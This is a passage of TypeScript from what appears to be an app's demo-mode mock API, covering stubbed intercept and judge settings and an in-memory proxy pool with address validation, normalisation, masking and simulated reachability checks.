  }
  if (path === "/intercept/tool-config") return { enabled_tools: ["bash"] };
  if (path === "/intercept/judge" && m === "GET")
    return {
      enabled: false,
      profile_id: 0,
      prompt: "",
      timeout_seconds: 15,
      fail_action: "allow",
      ask_timeout_seconds: 300,
      ask_timeout_action: "deny",
    };
  if (path === "/intercept/judge" && m === "PUT") return { ok: true };
  if (path === "/intercept/judge/usage" && m === "GET")
    return {
      calls: 0,
      input_tokens: 0,
      output_tokens: 0,
      cache_read_tokens: 0,
      cache_write_tokens: 0,
      daily: [],
    };

  // ── Side questions (/btw): no side-question sessions in the demo ──
  // Must match explicitly: a path ending in s is treated as a collection by the read fallback below and returns [], leaving items undefined.
  if (seg.at(-1) === "side-questions") {
    if (m === "GET") return { items: [], current: null, next_cursor: 0, snapshot: null };
    if (m === "POST") throw new Error("demo mode does not support side questions");
  }

  // ── Write fallback: succeed without persisting ──
  if (["POST", "PUT", "PATCH", "DELETE"].includes(m)) return { ok: true };

  // ── Read fallback: [] for collections, {} for the rest ──
  return /(\/(tasks|profiles|conversations|rules|history|projects|tokens|agents|servers|skills|tools|findings|intents)s?$)|s$/.test(
    path,
  )
    ? []
    : {};
}

let ssrfVerificationURL = "";

// Proxy pool (#545), in memory. Like the server, it never returns an address.
type MockPoolEntry = import("@/lib/types").ProxyPoolEntry;
const mockPool: MockPoolEntry[] = [];
const mockPoolAddresses = new WeakMap<MockPoolEntry, string>();

// Close to the server's NormalizeProxyAddress: scheme and host in lower case
// and the default port made explicit, so "http://h" and "http://h:80" are the
// same address. Known difference, demo only: URL canonicalizes shorthand and
// integer IPv4 hosts (127.1, 2130706433) that the server keeps as typed.
// Anything that does not parse is kept as typed.
function mockNormalizeProxyAddress(raw: string): string {
  const trimmed = raw.trim();
  try {
    const u = new URL(trimmed);
    const scheme = u.protocol.slice(0, -1).toLowerCase();
    const defaults: Record<string, string> = { http: "80", https: "443", socks5: "1080" };
    if (!(scheme in defaults)) return trimmed;
    const user = u.username ? `${u.username}${u.password ? `:${u.password}` : ""}@` : "";
    const port = String(Number(u.port || defaults[scheme]));
    return `${scheme}://${user}${u.hostname.toLowerCase()}:${port}`;
  } catch {
    return trimmed;
  }
}

// The handshake a reachability check reports, by scheme, as the server does.
function mockHandshake(address: string): "tcp" | "tls" | "socks5" | "socks5_auth" {
  if (address.startsWith("http://")) return "tcp";
  if (address.startsWith("https://")) return "tls";
  return address.includes("@") ? "socks5_auth" : "socks5";
}
// The server's checks on a new or edited entry, with its messages.
function mockInvalid(reason: string): Error {
  return new Error(`invalid proxy pool entry: ${reason}`);
}
function mockValidAddress(raw: string): string {
  const trimmed = raw.trim();
  if (!/^[a-z][a-z0-9+.-]*:\/\//i.test(trimmed)) {
    // The server checks the scheme first: "http:host" is then an opaque URL
    // (no path allowed), and "host:port" or a bare host has no usable scheme.
    if (/^(https?|socks5):/i.test(trimmed)) throw mockInvalid("a proxy address has no path, query or fragment");
    throw mockInvalid("use an http://, https:// or socks5:// address");
  }
  let u: URL;
  try {
    u = new URL(raw.trim());
  } catch {
    throw mockInvalid("the address does not parse as a URL");
  }
  if (!["http:", "https:", "socks5:"].includes(u.protocol.toLowerCase())) {
    throw mockInvalid("use an http://, https:// or socks5:// address");
  }
  // Read from the text as typed: URL resolves "/a/.." and drops a bare "?".
  const typed = raw.trim();
  const afterScheme = typed.slice(typed.indexOf("//") + 2);
  const authorityEnd = afterScheme.search(/[/?#\\]/);
  const rest = authorityEnd < 0 ? "" : afterScheme.slice(authorityEnd);
  if (rest !== "" && rest !== "/") throw mockInvalid("a proxy address has no path, query or fragment");
  if (!u.hostname) throw mockInvalid("the address has no host");
  const authority = authorityEnd < 0 ? afterScheme : afterScheme.slice(0, authorityEnd);
  if (authority.endsWith(":")) throw mockInvalid("the port is empty");
  if (u.port === "0") throw mockInvalid("the port must be between 1 and 65535");
  return mockNormalizeProxyAddress(raw);
}
function mockValidLabel(raw: unknown): string {
  const label = String(raw ?? "").trim();
  if (!label) throw mockInvalid("a label is required");
  if ([...label].length > 100) throw mockInvalid("the label exceeds 100 characters");
  return label;
}
function mockCheckDuplicate(address: string, self?: MockPoolEntry) {
  for (const x of mockPool) {
    if (x !== self && mockPoolAddresses.get(x) === address) {
      throw new Error("a proxy pool entry with this address already exists");
    }
  }
}
let mockPoolNextID = 1;
let mockGlobalProxySet = false;
let mockCheckURLSet = false;

// Settings with the pool's view, masked like the server's: a global proxy saved
// here deactivates the pool, and a masked value sent back keeps the stored one.
function mockSettings(patch?: Record<string, unknown>): unknown {
  const masked = (v: unknown) =>
    String(v ?? "")
      .trim()
      .startsWith("__masked__");
  if (patch && "global_proxy" in patch && !masked(patch.global_proxy)) {
    mockGlobalProxySet = String(patch.global_proxy ?? "").trim() !== "";
    for (const x of mockPool) x.active = false;
  }
  if (patch && "proxy_check_url" in patch && !masked(patch.proxy_check_url)) {
    mockCheckURLSet = String(patch.proxy_check_url ?? "").trim() !== "";
  }
  const active = mockPool.find((x) => x.active);
  const { global_proxy: _gp, proxy_check_url: _cu, ...rest } = patch ?? {};
  return {
    ...D.settings,
    ...rest,
    global_proxy: mockGlobalProxySet || active ? "__masked__" : "",
    global_proxy_pool_entry: active ? { id: active.id, label: active.label } : null,
    proxy_check_url: mockCheckURLSet ? "__masked__" : "",
    proxy_check_url_set: mockCheckURLSet,
  };
}

function mockProxyPool(m: string, seg: string[], b: Record<string, unknown>): unknown {
  const now = new Date().toISOString();
  if (seg.length === 1 && m === "GET") return structuredClone({ entries: mockPool });
  if (seg.length === 1 && m === "POST") {
    const label = mockValidLabel(b.label);
    const address = mockValidAddress(String(b.address ?? ""));
    mockCheckDuplicate(address);
    const e: MockPoolEntry = {
      id: mockPoolNextID++,
      label,
      address: "__masked__",
      address_set: true,
      enabled: b.enabled !== false,
      active: false,
      egress_ip: null,
      last_check_at: null,
      last_check_ok: null,
      created_at: now,
      updated_at: now,
    };
    mockPoolAddresses.set(e, address);
    mockPool.push(e);
    return structuredClone(e);
  }
  const e = mockPool.find((x) => x.id === Number(seg[1]));
  if (!e) throw new Error("proxy pool entry not found");
  const applied = { saved: true, recorder: "ok", browser_sync: "skipped", agents: "ok" } as const;
  if (seg.length === 2 && m === "PATCH") {
    if (b.enabled === false && e.active) throw new Error("the active proxy pool entry cannot be disabled or deleted");
    const label = typeof b.label === "string" ? mockValidLabel(b.label) : undefined;
    const typed = typeof b.address === "string" ? b.address.trim() : undefined;
    // The UI leaves the address out to keep it; a blank one is refused, as on the server.
    const address = typed === undefined || typed.startsWith("__masked__") ? "" : mockValidAddress(typed);
    if (address !== "") mockCheckDuplicate(address, e);
    if (label !== undefined) e.label = label;
    if (typeof b.enabled === "boolean") e.enabled = b.enabled;
    const moved = address !== "" && address !== mockPoolAddresses.get(e);
    if (moved) {
      mockPoolAddresses.set(e, address);
      e.egress_ip = null;
      e.last_check_at = null;
      e.last_check_ok = null;
    }
    e.updated_at = now;
    return structuredClone(moved && e.active ? { ...e, applied } : e);
  }
  if (seg.length === 2 && m === "DELETE") {
    if (e.active) throw new Error("the active proxy pool entry cannot be disabled or deleted");
    mockPool.splice(mockPool.indexOf(e), 1);
    return { deleted: e.id };
  }
  if (seg[2] === "activate" && m === "POST") {
    if (!e.enabled) throw new Error("a disabled proxy pool entry cannot be activated");
    for (const x of mockPool) x.active = x === e;
    mockGlobalProxySet = true;
    return structuredClone({ ...e, applied });
  }
  if (seg[2] === "check" && m === "POST") {
    const egressIP = mockCheckURLSet ? "203.0.113.7" : null;
    const check: NonNullable<MockPoolEntry["check"]> = egressIP
      ? { ok: true, mode: "echo", egress_ip: egressIP, latency_ms: 85 }
      : { ok: true, mode: "reachability", handshake: mockHandshake(mockPoolAddresses.get(e) ?? ""), latency_ms: 85 };
    e.egress_ip = egressIP;
    e.last_check_at = now;
    e.last_check_ok = check.ok;
    return structuredClone({ ...e, check });
  }
  throw new Error("mock: unsupported proxy pool route");
}
